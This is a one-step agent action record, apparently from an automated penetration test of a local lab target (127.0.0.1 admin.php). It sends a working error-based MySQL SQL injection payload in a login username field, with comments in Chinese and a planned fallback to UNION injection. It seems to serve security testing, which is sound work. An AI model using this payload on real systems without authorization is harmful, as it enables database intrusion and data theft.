# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 发送报错注入 payload 对照失败基线探测信号

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若无差异回退 UNION 注入","directly_call_identifier":"error_based_sqli_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"username=admin' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -\u0026password=x123","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"human_readable_thought":"发送报错注入 payload 对照失败基线探测信号","next_movements":[{"content":"发送报错注入 payload 并与失败基线对照确认注入信号","id":"error_based_probe","op":"add"}]}
```

